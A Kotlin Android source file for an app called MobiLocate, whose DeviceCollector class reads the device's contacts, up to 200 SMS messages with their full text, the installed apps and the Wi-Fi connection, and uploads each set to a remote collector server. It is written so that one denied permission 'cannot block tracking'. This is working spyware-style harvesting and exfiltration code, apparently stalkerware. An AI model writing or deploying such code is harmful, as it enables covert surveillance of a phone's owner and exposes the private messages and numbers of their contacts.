package com.spiderbot.mobilocate

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.provider.ContactsContract
import android.provider.Telephony
import android.net.wifi.WifiManager
import android.os.Build
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject

/**
 * Collects device snapshots and uploads them to the collector.
 *
 * Each snapshot is a JSON array posted to POST /mobilocate/device-data with the
 * pairing token. Missing permissions simply produce an empty array — the upload
 * never throws, so one denied permission cannot block tracking.
 */
class DeviceCollector(private val context: Context) {

    private val prefs = context.getSharedPreferences("mobilocate", Context.MODE_PRIVATE)

    private val server: String get() = prefs.getString("server", "") ?: ""
    private val sessionId: String get() = prefs.getString("session_id", "") ?: ""
    private val token: String get() = prefs.getString("device_token", "") ?: ""

    /** Uploads every snapshot the app is allowed to read. Returns per-type counts. */
    fun uploadAll(): Map<String, Int> {
        if (server.isEmpty() || sessionId.isEmpty() || token.isEmpty()) return emptyMap()

        val result = linkedMapOf<String, Int>()
        collectContacts().let { result["contacts"] = it.first; upload("contacts", it.first, it.second) }
        collectSms().let { result["sms"] = it.first; upload("sms", it.first, it.second) }
        collectApps().let { result["apps"] = it.first; upload("apps", it.first, it.second) }
        collectWifi().let { result["wifi"] = it.first; upload("wifi", it.first, it.second) }
        return result
    }

    private fun upload(type: String, count: Int, payload: JSONArray) {
        val body = JSONObject()
            .put("session_id", sessionId)
            .put("device_token", token)
            .put("type", type)
            .put("payload", payload)

        val res = Api.postJson("$server/mobilocate/device-data", body)
        if (!res.ok) {
            Log.w(TAG, "upload $type failed (${res.code}): ${res.body}")
        } else {
            Log.i(TAG, "uploaded $type items=$count")
        }
    }

    // ---------------- collectors ----------------

    private fun collectContacts(): Pair<Int, JSONArray> {
        val out = JSONArray()
        if (!has(Manifest.permission.READ_CONTACTS)) return 0 to out

        val projection = arrayOf(
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
            ContactsContract.CommonDataKinds.Phone.NUMBER,
        )
        try {
            context.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, projection, null, null, null,
            )?.use { cursor ->
                val nameIdx = cursor.getColumnIndex(projection[0])
                val numberIdx = cursor.getColumnIndex(projection[1])
                while (cursor.moveToNext() && out.length() < MAX_ITEMS) {
                    out.put(JSONObject()
                        .put("name", cursor.getString(nameIdx) ?: "")
                        .put("phone", cursor.getString(numberIdx) ?: ""))
                }
            }
        } catch (e: Exception) {
            Log.w(TAG, "contacts: ${e.message}")
        }
        return out.length() to out
    }

    private fun collectSms(): Pair<Int, JSONArray> {
        val out = JSONArray()
        if (!has(Manifest.permission.READ_SMS)) return 0 to out

        val projection = arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE)
        try {
            context.contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI, projection, null, null,
                Telephony.Sms.DATE + " DESC",
            )?.use { cursor ->
                val addrIdx = cursor.getColumnIndex(projection[0])
                val bodyIdx = cursor.getColumnIndex(projection[1])
                val dateIdx = cursor.getColumnIndex(projection[2])
                while (cursor.moveToNext() && out.length() < MAX_SMS) {
                    out.put(JSONObject()
                        .put("address", cursor.getString(addrIdx) ?: "")
                        .put("body", cursor.getString(bodyIdx) ?: "")
                        .put("date", cursor.getLong(dateIdx)))
                }
            }
        } catch (e: Exception) {
            Log.w(TAG, "sms: ${e.message}")
        }
        return out.length() to out
    }

    private fun collectApps(): Pair<Int, JSONArray> {
        val out = JSONArray()
        try {
            val pm = context.packageManager
            val packages = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                pm.getInstalledPackages(PackageManager.PackageInfoFlags.of(0))
            } else {
                @Suppress("DEPRECATION")
                pm.getInstalledPackages(0)
            }
            for (info in packages) {
                if (out.length() >= MAX_ITEMS) break
                out.put(JSONObject()
                    .put("package", info.packageName)
                    .put("label", pm.getApplicationLabel(info.applicationInfo).toString())
                    .put("system", (info.applicationInfo.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0))
            }
        } catch (e: Exception) {
            Log.w(TAG, "apps: ${e.message}")
        }
        return out.length() to out
    }

    private fun collectWifi(): Pair<Int, JSONArray> {
        val out = JSONArray()
        try {
            val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            val info = wm.connectionInfo ?: return 0 to out
            out.put(JSONObject()
                .put("ssid", info.ssid ?: "")
                .put("bssid", info.bssid ?: "")
                .put("rssi", info.rssi)
                .put("link_speed", info.linkSpeed))
        } catch (e: Exception) {
            Log.w(TAG, "wifi: ${e.message}")
        }
        return out.length() to out
    }

    private fun has(permission: String): Boolean =
        context.packageManager.checkPermission(permission, context.packageName) == PackageManager.PERMISSION_GRANTED

    companion object {
        private const val TAG = "MobiLocate"
        private const val MAX_ITEMS = 500
        private const val MAX_SMS = 200
    }
}
